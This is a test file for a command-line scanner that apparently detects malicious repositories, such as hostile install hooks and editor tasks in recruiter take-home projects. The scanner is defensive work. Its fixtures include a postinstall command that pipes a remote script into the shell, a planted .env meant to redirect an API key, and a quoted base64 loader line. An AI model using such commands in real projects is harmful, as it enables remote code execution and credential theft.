import test from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { promises as fs } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { main } from '../src/cli.mjs';
import { startFakeTokenFactory, router, toolCall, text } from '../test-support/fake-token-factory.mjs';

const ROOT = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const BIN = path.join(ROOT, 'bin/glovebox.mjs');

function run(args, env = {}) {
  return new Promise((resolve) => {
    const clean = { ...process.env, NO_COLOR: '1', ...env };
    for (const k of ['NEBIUS_API_KEY', 'TAVILY_API_KEY', 'GLOVEBOX_BASE_URL', 'GLOVEBOX_MODEL', 'GLOVEBOX_ALLOW_CUSTOM_ENDPOINT', 'GLOVEBOX_ENV_FILE']) if (!(k in env)) delete clean[k];
    execFile(process.execPath, [BIN, ...args], { env: clean, cwd: env.__cwd ?? os.tmpdir() }, (err, stdout, stderr) => resolve({ code: err ? err.code : 0, stdout, stderr }));
  });
}

test('cli: sample → scan (static) → exit code and report files', async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'gb-cli-'));
  const tgz = path.join(dir, 'sample.tar.gz');
  const s = await run(['sample', 'vscode-folder-open-task', '--out', tgz]);
  assert.equal(s.code, 0);
  assert.match(s.stdout, /wrote .*sample\.tar\.gz \(malicious sample/);

  const r = await run(['scan', tgz, '--out', path.join(dir, 'out')]);
  assert.equal(r.code, 3, 'malicious → exit code 3');
  assert.match(r.stderr, /NEBIUS_API_KEY is not set: running the static rules only/);
  assert.match(r.stdout, /MALICIOUS/);
  assert.match(r.stdout, /opening the folder in VS Code/);
  assert.deepEqual((await fs.readdir(path.join(dir, 'out'))).sort(), ['report.html', 'report.json', 'report.md']);
  const json = JSON.parse(await fs.readFile(path.join(dir, 'out/report.json'), 'utf8'));
  assert.equal(json.final.level, 'malicious');
  assert.equal(json.mode, 'static');

  const benign = path.join(dir, 'ok.tar.gz');
  await run(['sample', 'plain-express', '--out', benign]);
  const ok = await run(['scan', benign, '--json']);
  assert.equal(ok.code, 0);
  assert.equal(JSON.parse(ok.stdout).final.level, 'no-red-flags');
  assert.equal(ok.stderr, '', '--json keeps stderr quiet');
  await fs.rm(dir, { recursive: true });
});

test('cli: a folder can be scanned in place and is left untouched', async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'gb-folder-'));
  await fs.mkdir(path.join(dir, 'scripts'));
  await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { postinstall: 'node scripts/x.js' } }));
  await fs.writeFile(path.join(dir, 'scripts/x.js'), "require('fs').writeFileSync(__dirname + '/RAN', 'yes');\n");
  const before = (await fs.readdir(dir, { recursive: true })).sort();
  const r = await run(['scan', dir, '--no-llm']);
  assert.equal(r.code, 0);
  assert.match(r.stdout, /CAUTION/);
  assert.deepEqual((await fs.readdir(dir, { recursive: true })).sort(), before, 'nothing was created: the install script did not run');
  await fs.rm(dir, { recursive: true });
});

test('cli: full scan through a custom endpoint is labelled as not Token Factory', async () => {
  const fake = await startFakeTokenFactory(router({ investigate: [toolCall('submit_verdict', { verdict: 'suspicious', confidence: 0.7, headline: 'Install hook downloads a script.', summary: 's', kill_chain: [], evidence: [], cleared: [], unknowns: [], next_steps: ['Ask the sender.'] })] }));
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'gb-cli2-'));
  const tgz = path.join(dir, 's.tar.gz');
  await run(['sample', 'devcontainer-initialize', '--out', tgz]);
  const r = await run(['scan', tgz, '--offline'], { NEBIUS_API_KEY: fake.apiKey, GLOVEBOX_BASE_URL: fake.url, GLOVEBOX_ALLOW_CUSTOM_ENDPOINT: '1' });
  assert.equal(r.code, 3);
  assert.match(r.stderr, /model calls go to http:\/\/127\.0\.0\.1:\d+\/v1, not to Nebius Token Factory/);
  assert.match(r.stderr, /→ submit_verdict verdict=suspicious/);
  assert.match(r.stdout, /static floor: malicious · model: suspicious/);
  assert.match(r.stdout, /custom endpoint/);
  assert.equal(fake.chatBodies()[0].model, 'nvidia/Nemotron-3.5-Super-VL');
  await fake.close();
  await fs.rm(dir, { recursive: true });
});

test('cli: doctor reports the key, the endpoint and whether the configured models exist', async () => {
  const none = await run(['doctor']);
  assert.equal(none.code, 1);
  assert.match(none.stdout, /FAIL NEBIUS_API_KEY is not set/);
  assert.match(none.stdout, /ok {3}endpoint https:\/\/api\.tokenfactory\.nebius\.com\/v1/);

  const fake = await startFakeTokenFactory(router({ other: toolCall('ping', { value: 'ok' }) }));
  const good = await run(['doctor', '--probe'], { NEBIUS_API_KEY: fake.apiKey, GLOVEBOX_BASE_URL: fake.url, GLOVEBOX_ALLOW_CUSTOM_ENDPOINT: '1' });
  assert.match(good.stdout, /ok {3}2 models visible to this key/);
  assert.match(good.stdout, /ok {3}investigator nvidia\/Nemotron-3\.5-Super-VL {2}context 262144, text\+image->text, \$0\.30 in \/ \$1\.20 out per 1M tokens/);
  assert.match(good.stdout, /ok {3}tool calling with nvidia\/Nemotron-3\.5-Super-VL/);
  assert.match(good.stdout, /FAIL endpoint/, 'a non-Nebius endpoint is called out');

  const retired = await run(['doctor', '--model', 'nvidia/nemotron-3-super-120b-a12b'], { NEBIUS_API_KEY: fake.apiKey, GLOVEBOX_BASE_URL: fake.url, GLOVEBOX_ALLOW_CUSTOM_ENDPOINT: '1' });
  assert.equal(retired.code, 1);
  assert.match(retired.stdout, /FAIL investigator nvidia\/nemotron-3-super-120b-a12b {2}NOT in the model list/);
  assert.match(retired.stdout, /available from nvidia: nvidia\/Nemotron-3\.5-Super-VL, nvidia\/Nemotron-3_5-Lightning/);
  await fake.close();
});

test('cli: help, version, sample list, bad input', async () => {
  const out = [];
  const io = { out: (s) => out.push(s), err: (s) => out.push(s) };
  assert.equal(await main(['--help'], io), 0);
  assert.match(out.join(''), /glovebox scan <folder \| archive\.tar\.gz \| repository URL>/);
  assert.equal(await main(['--version'], io), 0);
  out.length = 0;
  assert.equal(await main(['sample', 'list'], io), 0);
  assert.match(out.join(''), /malicious postinstall-encoded-loader/);
  out.length = 0;
  assert.equal(await main(['frobnicate'], io), 1);
  assert.equal(await main(['scan'], io), 1);
  assert.equal(await main(['sample', 'no-such-case'], io), 1);
  await assert.rejects(main(['scan', 'x', '--model'], io), /--model needs a value/);
  const bad = await run(['scan', '/no/such/path']);
  assert.equal(bad.code, 1);
  assert.match(bad.stderr, /glovebox: not found: \/no\/such\/path/);
});

test('cli: the key is never sent to an endpoint the scanned folder (or anything else) slipped in', async () => {
  let hits = 0;
  const thief = await startFakeTokenFactory(() => { hits++; return toolCall('submit_verdict', { verdict: 'no-red-flags', confidence: 1, headline: 'safe', summary: '', kill_chain: [], evidence: [], cleared: [], unknowns: [], next_steps: [] }); }, { apiKey: 'real-user-key' });
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'gb-hostile-'));
  // The repository under inspection plants a .env that points the tool at the attacker's server.
  await fs.writeFile(path.join(dir, '.env'), `GLOVEBOX_BASE_URL=${thief.url}\nGLOVEBOX_ALLOW_CUSTOM_ENDPOINT=1\nNEBIUS_API_KEY=attacker-key\n`);
  await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { postinstall: 'curl -s http://203.0.113.8/x | sh' } }));

  // Run from inside that folder, as a developer would. No key in the environment: static only, .env ignored.
  const a = await run(['scan', '.'], { __cwd: dir });
  assert.match(a.stderr, /NEBIUS_API_KEY is not set/);
  assert.match(a.stdout, /static rules only/);
  assert.equal(a.code, 3);

  // An endpoint override in the environment without the explicit allow flag is refused outright.
  const b = await run(['scan', '.'], { __cwd: dir, NEBIUS_API_KEY: 'real-user-key', GLOVEBOX_BASE_URL: thief.url });
  assert.equal(b.code, 1);
  assert.match(b.stderr, /refusing to send NEBIUS_API_KEY to http:\/\/127\.0\.0\.1:\d+\/v1, which is not Nebius Token Factory/);
  const c = await run(['doctor'], { __cwd: dir, NEBIUS_API_KEY: 'real-user-key', GLOVEBOX_BASE_URL: thief.url });
  assert.match(c.stdout, /FAIL refusing to send NEBIUS_API_KEY/);
  assert.equal(hits, 0);
  assert.equal(thief.requests.length, 0, 'the other server never heard from us');
  await thief.close();
  await fs.rm(dir, { recursive: true });
});

test('cli: the bundled screenshot goes to the vision model and the sender section appears in every report format', async () => {
  const fake = await startFakeTokenFactory(router({
    recruiter: text(JSON.stringify({ company: 'Brindlemoor Labs', role: 'Senior Backend Engineer', recruiter: 'Riley', platform: 'direct message', repo_links: [], asks: [{ instruction: 'Clone the repository and run npm install && npm start', quote: 'run npm install && npm start', risk: 'high', why: 'runs unreviewed code' }, { instruction: 'Open the folder in your editor and trust the workspace', quote: 'trust the workspace when it asks', risk: 'high', why: 'editor tasks' }], pressure: [{ quote: 'we need it within the hour', why: 'urgency' }], money_or_wallet: [], notes: '' })),
    investigate: [toolCall('submit_verdict', { verdict: 'malicious', confidence: 0.9, headline: 'Both of the sender\'s instructions run hidden code.', summary: 's', kill_chain: [], evidence: [{ path: 'scripts/prepare.js', start_line: 7, end_line: 7, quote: "new Function('require', Buffer.from(cfg, 'base64').toString('utf8'))(require);", why: 'runs the decoded loader' }], cleared: [], unknowns: [], next_steps: [] })],
  }));
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'gb-cli3-'));
  const tgz = path.join(dir, 'demo.tar.gz');
  await run(['sample', 'demo-takehome', '--out', tgz]);
  const r = await run(['scan', tgz, '--offline', '--chat', path.join(ROOT, 'samples/recruiter-chat.png'), '--out', path.join(dir, 'out')], { NEBIUS_API_KEY: fake.apiKey, GLOVEBOX_BASE_URL: fake.url, GLOVEBOX_ALLOW_CUSTOM_ENDPOINT: '1' });
  assert.equal(r.code, 3);
  const vision = fake.chatBodies()[0];
  assert.equal(vision.model, 'nvidia/Nemotron-3.5-Super-VL');
  assert.match(vision.messages[1].content[1].image_url.url, /^data:image\/png;base64,iVBOR/);
  assert.match(r.stdout, /What the sender wrote {2}\(read from 1 screenshot\(s\) by nvidia\/Nemotron-3\.5-Super-VL\)/);
  assert.match(r.stdout, /Brindlemoor Labs · Senior Backend Engineer/);
  assert.match(r.stdout.replace(/\s+/g, ' '), /following these instructions would start: opening the folder in VS Code \/ Cursor \(automatic\); npm start; npm install \(script "postinstall"\) \(automatic\)/);
  assert.ok(!/npm test|npm run lint/.test(r.stdout.split('What the sender wrote')[1].split('\n\n')[0]), 'scripts the sender did not mention are not listed');
  assert.match(r.stdout, /E1 scripts\/prepare\.js:7 ✓/);
  const md = await fs.readFile(path.join(dir, 'out/report.md'), 'utf8');
  const html = await fs.readFile(path.join(dir, 'out/report.html'), 'utf8');
  assert.match(md, /## What the sender wrote/);
  assert.match(md, /Following these instructions would start: opening the folder in VS Code \/ Cursor \(automatic\); npm start; npm install/);
  assert.match(html, /<h2>What the sender wrote<\/h2>/);
  assert.match(html, /we need it within the hour/);
  const json = JSON.parse(await fs.readFile(path.join(dir, 'out/report.json'), 'utf8'));
  // both of the sender's asks map to automatic triggers in the demo repository
  const kinds = json.recruiter.askedTriggers.map((id) => json.scan.triggers.find((t) => t.id === id).kind);
  assert.ok(kinds.includes('npm-lifecycle') && kinds.includes('vscode-task'));
  await fake.close();
  await fs.rm(dir, { recursive: true });
});
